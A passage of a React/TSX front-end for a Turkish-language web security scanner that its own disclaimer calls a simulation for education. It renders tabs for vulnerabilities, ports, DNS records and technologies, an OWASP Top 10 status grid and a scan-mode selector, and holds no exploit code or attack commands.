      <div className="flex flex-wrap gap-2 border-b border-cyber-border pb-2">
        {[
          { id: 'overview', label: 'Genel Bakış', icon: BarChart3 },
          { id: 'vulnerabilities', label: `Açıklar (${result.totalVulnerabilities})`, icon: Bug },
          { id: 'ports', label: `Portlar (${result.ports.length})`, icon: Network },
          { id: 'dns', label: 'DNS', icon: Globe },
          { id: 'tech', label: 'Teknolojiler', icon: Layers },
          { id: 'network', label: 'Ağ Haritası', icon: Map },
        ].map(tab => (
          <button
            key={tab.id}
            onClick={() => setActiveTab(tab.id as any)}
            className={`px-3 py-2 rounded-lg text-sm font-medium flex items-center gap-2 transition-all ${
              activeTab === tab.id
                ? 'bg-cyber-green/20 text-cyber-green border border-cyber-green/50'
                : 'text-gray-400 hover:text-white hover:bg-white/5'
            }`}
          >
            <tab.icon size={14} />
            {tab.label}
          </button>
        ))}
      </div>

      {/* Tab Content */}
      <AnimatePresence mode="wait">
        {activeTab === 'overview' && (
          <motion.div key="overview" initial={{ opacity: 0 }} animate={{ opacity: 1 }} className="space-y-4">
            {/* Server Info */}
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Server size={18} className="text-cyber-blue" /> Sunucu & Altyapı Bilgileri
              </h3>
              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-3">
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">IP Adresi</span>
                  <p className="text-white font-mono text-sm">{result.serverInfo.ip}</p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">Konum</span>
                  <p className="text-white text-sm">{result.serverInfo.country}</p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">ASN</span>
                  <p className="text-white font-mono text-xs">{result.serverInfo.asn}</p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">Web Sunucu</span>
                  <p className="text-white font-mono text-sm">{result.serverInfo.server}</p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">Teknoloji Stack</span>
                  <p className="text-white text-sm">{result.serverInfo.technology}</p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">SSL/TLS</span>
                  <p className={`font-mono text-sm ${result.serverInfo.ssl.includes('Geçerli') || result.serverInfo.ssl.includes('TLS 1.3') ? 'text-green-400' : result.serverInfo.ssl.includes('Yok') || result.serverInfo.ssl.includes('Geçersiz') ? 'text-red-400' : 'text-yellow-400'}`}>
                    {result.serverInfo.ssl}
                  </p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">SSL Grade</span>
                  <p className={`text-lg font-bold ${result.serverInfo.sslGrade === 'A+' ? 'text-green-400' : result.serverInfo.sslGrade === 'F' ? 'text-red-400' : 'text-yellow-400'}`}>
                    {result.serverInfo.sslGrade}
                  </p>
                </div>
                <div className="bg-black/30 rounded-lg p-3">
                  <span className="text-gray-500 text-xs">İfşa Header'lar</span>
                  <div className="space-y-0.5">
                    {result.serverInfo.headers.map((h, i) => (
                      <p key={i} className="text-yellow-400 font-mono text-[10px] truncate">{h}</p>
                    ))}
                  </div>
                </div>
              </div>
            </div>

            {/* OWASP Top 10 Status */}
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Shield size={18} className="text-cyber-purple" /> OWASP Top 10 (2021) Durumu
              </h3>
              <div className="grid grid-cols-1 md:grid-cols-2 gap-2">
                {[
                  { id: 'A01', name: 'Broken Access Control', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A01')) },
                  { id: 'A02', name: 'Cryptographic Failures', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A02')) },
                  { id: 'A03', name: 'Injection', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A03')) },
                  { id: 'A04', name: 'Insecure Design', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A04')) },
                  { id: 'A05', name: 'Security Misconfiguration', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A05')) },
                  { id: 'A06', name: 'Vulnerable Components', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A06')) },
                  { id: 'A07', name: 'Auth Failures', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A07')) },
                  { id: 'A08', name: 'Data Integrity Failures', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A08')) },
                  { id: 'A09', name: 'Logging Failures', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A09')) },
                  { id: 'A10', name: 'SSRF', found: result.vulnerabilities.some(v => v.owaspCategory.includes('A10')) },
                ].map(item => (
                  <div key={item.id} className={`flex items-center gap-3 p-2 rounded-lg ${item.found ? 'bg-red-500/10 border border-red-500/20' : 'bg-green-500/5 border border-green-500/20'}`}>
                    {item.found ? <XCircle size={16} className="text-red-400" /> : <CheckCircle size={16} className="text-green-400" />}
                    <span className="text-xs text-gray-400 font-mono">{item.id}</span>
                    <span className={`text-sm ${item.found ? 'text-red-300' : 'text-green-300'}`}>{item.name}</span>
                  </div>
                ))}
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'vulnerabilities' && (
          <motion.div key="vulns" initial={{ opacity: 0 }} animate={{ opacity: 1 }} className="space-y-3">
            {result.vulnerabilities
              .sort((a, b) => {
                const order = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
                return order[a.severity] - order[b.severity];
              })
              .map((vuln, index) => (
                <VulnerabilityCard key={vuln.id} vuln={vuln} index={index} />
              ))}
          </motion.div>
        )}

        {activeTab === 'ports' && (
          <motion.div key="ports" initial={{ opacity: 0 }} animate={{ opacity: 1 }}>
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Network size={18} className="text-cyber-green" /> Açık Portlar & Servisler
              </h3>
              <div className="overflow-x-auto">
                <table className="w-full text-sm">
                  <thead>
                    <tr className="text-gray-500 border-b border-cyber-border">
                      <th className="text-left py-2 px-3">Port</th>
                      <th className="text-left py-2 px-3">Servis</th>
                      <th className="text-left py-2 px-3">Versiyon</th>
                      <th className="text-left py-2 px-3">Durum</th>
                      <th className="text-left py-2 px-3">Risk</th>
                    </tr>
                  </thead>
                  <tbody>
                    {result.ports.map((port, i) => (
                      <tr key={i} className="border-b border-cyber-border/50 hover:bg-white/5">
                        <td className="py-2 px-3 font-mono text-cyber-green">{port.port}</td>
                        <td className="py-2 px-3 text-white">{port.service}</td>
                        <td className="py-2 px-3 text-gray-400 font-mono text-xs">{port.version}</td>
                        <td className="py-2 px-3">
                          <span className="text-green-400 flex items-center gap-1">
                            <span className="w-2 h-2 bg-green-400 rounded-full"></span> {port.state}
                          </span>
                        </td>
                        <td className="py-2 px-3">
                          <span className={`px-2 py-0.5 rounded text-xs font-bold ${
                            port.risk === 'critical' ? 'bg-red-500/20 text-red-400' :
                            port.risk === 'high' ? 'bg-orange-500/20 text-orange-400' :
                            port.risk === 'medium' ? 'bg-yellow-500/20 text-yellow-400' :
                            'bg-blue-500/20 text-blue-400'
                          }`}>
                            {port.risk.toUpperCase()}
                          </span>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'dns' && (
          <motion.div key="dns" initial={{ opacity: 0 }} animate={{ opacity: 1 }}>
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Globe size={18} className="text-cyber-blue" /> DNS Kayıtları
              </h3>
              <div className="overflow-x-auto">
                <table className="w-full text-sm">
                  <thead>
                    <tr className="text-gray-500 border-b border-cyber-border">
                      <th className="text-left py-2 px-3">Tip</th>
                      <th className="text-left py-2 px-3">İsim</th>
                      <th className="text-left py-2 px-3">Değer</th>
                      <th className="text-left py-2 px-3">TTL</th>
                    </tr>
                  </thead>
                  <tbody>
                    {result.dns.map((record, i) => (
                      <tr key={i} className="border-b border-cyber-border/50 hover:bg-white/5">
                        <td className="py-2 px-3">
                          <span className="bg-cyber-blue/20 text-cyber-blue px-2 py-0.5 rounded text-xs font-bold">{record.type}</span>
                        </td>
                        <td className="py-2 px-3 text-white font-mono text-xs">{record.name}</td>
                        <td className="py-2 px-3 text-gray-300 font-mono text-xs">{record.value}</td>
                        <td className="py-2 px-3 text-gray-500">{record.ttl}s</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'tech' && (
          <motion.div key="tech" initial={{ opacity: 0 }} animate={{ opacity: 1 }}>
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Layers size={18} className="text-cyber-purple" /> Teknoloji Stack & Bileşen Analizi
              </h3>
              <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
                {result.technologies.map((tech, i) => (
                  <div key={i} className="bg-black/30 rounded-lg p-3 flex items-center justify-between">
                    <div>
                      <span className="text-gray-500 text-xs">{tech.category}</span>
                      <p className="text-white font-bold">{tech.technology}</p>
                      <p className="text-gray-400 text-xs font-mono">v{tech.version}</p>
                    </div>
                    <div className={`text-right ${tech.vulnerabilities > 0 ? 'text-red-400' : 'text-green-400'}`}>
                      <div className="text-lg font-bold">{tech.vulnerabilities}</div>
                      <div className="text-[10px]">CVE Bulundu</div>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'network' && (
          <motion.div key="network" initial={{ opacity: 0 }} animate={{ opacity: 1 }}>
            <div className="glass-card rounded-xl p-5">
              <h3 className="text-white font-bold text-base mb-4 flex items-center gap-2">
                <Map size={18} className="text-cyber-green" /> Ağ Topolojisi Haritası
              </h3>
              <NetworkMapVisualization data={result.networkMap} />
              <div className="mt-4 grid grid-cols-2 md:grid-cols-5 gap-2">
                {result.networkMap.nodes.map(node => (
                  <div key={node.id} className="bg-black/30 rounded-lg p-2 text-center">
                    <span className="text-xs text-gray-400">{node.label}</span>
                  </div>
                ))}
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Disclaimer */}
      <div className="glass-card rounded-xl p-4 border-yellow-500/30">
        <div className="flex items-start gap-3">
          <FileWarning className="text-yellow-400 flex-shrink-0 mt-1" size={20} />
          <div>
            <h4 className="text-yellow-400 font-bold text-sm">Yasal Uyarı & Sorumluluk Reddi</h4>
            <p className="text-gray-400 text-xs mt-1 leading-relaxed">
              Bu tarama <strong>simülasyon ve eğitim amaçlıdır</strong>. Gerçek güvenlik açıklarını tespit etmek için
              yetkili sızma testi (penetration testing) araçları (Burp Suite, OWASP ZAP, Nessus, Nuclei vb.) ve
              profesyonel güvenlik uzmanları kullanılmalıdır. İzinsiz güvenlik taraması yapmak birçok ülkede
              <strong> yasal suçtur</strong> (TCK 243-244). Bu aracı sadece kendi sistemlerinizde veya yazılı izin aldığınız
              sistemlerde kullanın.
            </p>
          </div>
        </div>
      </div>
    </motion.div>
  );
}

// Main App
export default function App() {
  const [url, setUrl] = useState('');
  const [scanMode, setScanMode] = useState<'quick' | 'standard' | 'full'>('full');
  const [phase, setPhase] = useState<'input' | 'scanning' | 'results'>('input');
  const [result, setResult] = useState<ScanResult | null>(null);

  const handleScan = useCallback(() => {
    if (!url.trim()) return;
    let targetUrl = url.trim();
    if (!targetUrl.startsWith('http://') && !targetUrl.startsWith('https://')) {
      targetUrl = 'https://' + targetUrl;
    }
    setPhase('scanning');
    setTimeout(() => {
      setResult(generateScanResults(targetUrl, scanMode));
    }, 100);
  }, [url, scanMode]);

  const handleScanComplete = () => setPhase('results');
  const handleReset = () => { setPhase('input'); setResult(null); };

  return (
    <div className="min-h-screen bg-cyber-darker relative overflow-hidden">
      {/* Background */}
      <div className="fixed inset-0 pointer-events-none">
        <div className="absolute inset-0 bg-[radial-gradient(ellipse_at_top,rgba(0,255,65,0.05),transparent_50%)]" />
        <div className="absolute inset-0 bg-[radial-gradient(ellipse_at_bottom_right,rgba(0,170,255,0.03),transparent_50%)]" />
        <div className="absolute inset-0 opacity-[0.02]" style={{
          backgroundImage: 'linear-gradient(rgba(0,255,65,0.3) 1px, transparent 1px), linear-gradient(90deg, rgba(0,255,65,0.3) 1px, transparent 1px)',
          backgroundSize: '50px 50px'
        }} />
      </div>

      <div className="relative z-10 px-4 py-8">
        {/* Header */}
        <header className="text-center mb-10">
          <motion.div initial={{ opacity: 0, y: -20 }} animate={{ opacity: 1, y: 0 }} className="flex items-center justify-center gap-3 mb-4">
            <div className="relative">
              <ShieldAlert className="text-cyber-green" size={52} />
              <motion.div
                animate={{ scale: [1, 1.2, 1], opacity: [0.5, 1, 0.5] }}
                transition={{ duration: 2, repeat: Infinity }}
                className="absolute inset-0 bg-cyber-green/20 rounded-full blur-xl"
              />
            </div>
          </motion.div>
          <motion.h1
            initial={{ opacity: 0, y: -20 }} animate={{ opacity: 1, y: 0 }} transition={{ delay: 0.1 }}
            className="text-4xl md:text-6xl font-bold gradient-text mb-3"
          >
            WebSec Scanner
          </motion.h1>
          <motion.p
            initial={{ opacity: 0 }} animate={{ opacity: 1 }} transition={{ delay: 0.2 }}
            className="text-gray-400 text-base md:text-lg max-w-2xl mx-auto"
          >
            Gelişmiş Web Güvenliği Analiz Platformu | OWASP Top 10 | 30+ Açık Türü | Derin Tarama
          </motion.p>
        </header>

        <AnimatePresence mode="wait">
          {phase === 'input' && (
            <motion.div key="input" initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -20 }} className="w-full max-w-4xl mx-auto">
              {/* URL Input & Mode Selection */}
              <div className="glass-card rounded-xl p-6 mb-6">
                <label className="text-gray-400 text-sm mb-3 block flex items-center gap-2">
                  <Target size={16} /> Hedef URL
                </label>
                <div className="flex flex-col sm:flex-row gap-3 mb-5">
                  <div className="flex-1 relative">
                    <input
                      type="text" value={url}
                      onChange={(e) => setUrl(e.target.value)}
                      onKeyDown={(e) => e.key === 'Enter' && handleScan()}
                      placeholder="example.com veya https://example.com"
                      className="w-full bg-black/50 border border-cyber-border rounded-lg px-4 py-3 text-white placeholder-gray-600 focus:outline-none focus:border-cyber-green transition-colors font-mono"
                    />
                    <div className="absolute right-3 top-1/2 -translate-y-1/2">
                      <Unlock size={16} className="text-gray-600" />
                    </div>
                  </div>
                  <button
                    onClick={handleScan} disabled={!url.trim()}
                    className="px-8 py-3 bg-cyber-green/10 border border-cyber-green/50 text-cyber-green font-bold rounded-lg hover:bg-cyber-green/20 transition-all disabled:opacity-30 disabled:cursor-not-allowed flex items-center justify-center gap-2 pulse-glow"
                  >
                    <Search size={18} /> Tara
                  </button>
                </div>

                {/* Scan Mode */}
                <label className="text-gray-400 text-sm mb-3 block flex items-center gap-2">
                  <Settings size={16} /> Tarama Modu
                </label>
                <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                  {[
                    { id: 'quick' as const, name: 'Hızlı Tarama', desc: 'Temel kontroller, ~15 saniye', icon: Zap, checks: '50+ kontrol' },
                    { id: 'standard' as const, name: 'Standart Tarama', desc: 'OWASP Top 10, ~45 saniye', icon: Shield, checks: '150+ kontrol' },
                    { id: 'full' as const, name: 'Derin Tarama (Full)', desc: 'Kapsamlı analiz, ~2 dakika', icon: Skull, checks: '500+ kontrol' },
                  ].map(mode => (
                    <button
                      key={mode.id}
                      onClick={() => setScanMode(mode.id)}
                      className={`p-4 rounded-lg border text-left transition-all ${
                        scanMode === mode.id
                          ? 'bg-cyber-green/10 border-cyber-green/50 text-cyber-green'
                          : 'bg-black/30 border-cyber-border text-gray-400 hover:border-gray-600'
                      }`}
                    >
                      <div className="flex items-center gap-2 mb-1">
                        <mode.icon size={18} />
                        <span className="font-bold text-sm">{mode.name}</span>
                      </div>
                      <p className="text-xs opacity-70">{mode.desc}</p>
                      <p className="text-xs mt-1 opacity-50">{mode.checks}</p>
                    </button>
                  ))}
                </div>
              </div>

              {/* Features Grid */}
              <div className="grid grid-cols-2 md:grid-cols-4 gap-3 mb-6">
                {[
                  { icon: Bug, title: '30+ Açık Türü', color: 'text-red-400' },
                  { icon: Network, title: 'Port Tarama', color: 'text-cyber-green' },
                  { icon: Globe, title: 'DNS Analizi', color: 'text-cyber-blue' },
                  { icon: Layers, title: 'Tech Fingerprint', color: 'text-cyber-purple' },
                  { icon: Shield, title: 'OWASP Top 10', color: 'text-yellow-400' },
                  { icon: Key, title: 'Auth Test', color: 'text-orange-400' },
                  { icon: Database, title: 'DB Exposure', color: 'text-pink-400' },
                  { icon: Cpu, title: 'RCE Detection', color: 'text-red-300' },
                ].map((feat, i) => (
                  <motion.div
                    key={i}
                    initial={{ opacity: 0, y: 20 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.1 * i }}
                    className="glass-card rounded-lg p-3 text-center"
                  >
                    <feat.icon className={`${feat.color} mx-auto mb-1`} size={22} />
                    <p className="text-xs text-gray-300">{feat.title}</p>
                  </motion.div>
                ))}
              </div>

              {/* Info */}
              <motion.div initial={{ opacity: 0 }} animate={{ opacity: 1 }} transition={{ delay: 0.6 }} className="glass-card rounded-xl p-5 border-cyber-blue/30">
                <div className="flex items-start gap-3">
                  <Info className="text-cyber-blue flex-shrink-0 mt-1" size={20} />
                  <div>
                    <h4 className="text-cyber-blue font-bold text-sm mb-1">Kapsamlı Analiz</h4>
                    <p className="text-gray-400 text-xs leading-relaxed">
                      Bu araç, web sitelerini çok katmanlı olarak analiz eder: <strong>DNS çözümleme</strong>,
                      <strong> port tarama</strong>, <strong>SSL/TLS analizi</strong>, <strong>teknoloji fingerprinting</strong>,
                      <strong> OWASP Top 10 kontrolü</strong>, <strong>API güvenlik testi</strong>, <strong>authentication analizi</strong>,
                      <strong> injection testleri</strong> (SQLi, XSS, SSTI, XXE, SSRF), <strong>yetkilendirme kontrolleri</strong> (IDOR, privilege escalation),
                      <strong> kriptografi denetimi</strong> ve <strong>yapılandırma analizi</strong> gerçekleştirir.
                      Her açık için CVSS skoru, exploit kodu, saldırı senaryosu ve çözüm önerisi sunulur.
                    </p>
                  </div>
                </div>
              </motion.div>
            </motion.div>
          )}

          {phase === 'scanning' && (
            <motion.div key="scanning" initial={{ opacity: 0 }} animate={{ opacity: 1 }} exit={{ opacity: 0 }}>
              <ScanAnimation onComplete={handleScanComplete} mode={scanMode} url={url} />
            </motion.div>
          )}

          {phase === 'results' && result && (
            <motion.div key="results" initial={{ opacity: 0 }} animate={{ opacity: 1 }} exit={{ opacity: 0 }}>
              <ResultsDashboard result={result} />
              <div className="text-center mt-8">
                <button
                  onClick={handleReset}
                  className="px-6 py-3 bg-cyber-blue/10 border border-cyber-blue/50 text-cyber-blue font-bold rounded-lg hover:bg-cyber-blue/20 transition-all flex items-center gap-2 mx-auto"
                >
                  <Search size={18} /> Yeni Tarama Yap
                </button>
              </div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* Footer */}
        <footer className="text-center mt-16 text-gray-600 text-xs space-y-1">
          <p>⚠️ Bu araç eğitim ve farkındalık amaçlıdır. İzinsiz tarama yapmak yasal suçtur (TCK 243-244).</p>
          <p>WebSec Scanner v4.1.0 | OWASP Top 10 2021 Uyumlu | 30+ Açık Türü | 500+ Kontrol</p>
        </footer>
      </div>
    </div>
  );
}
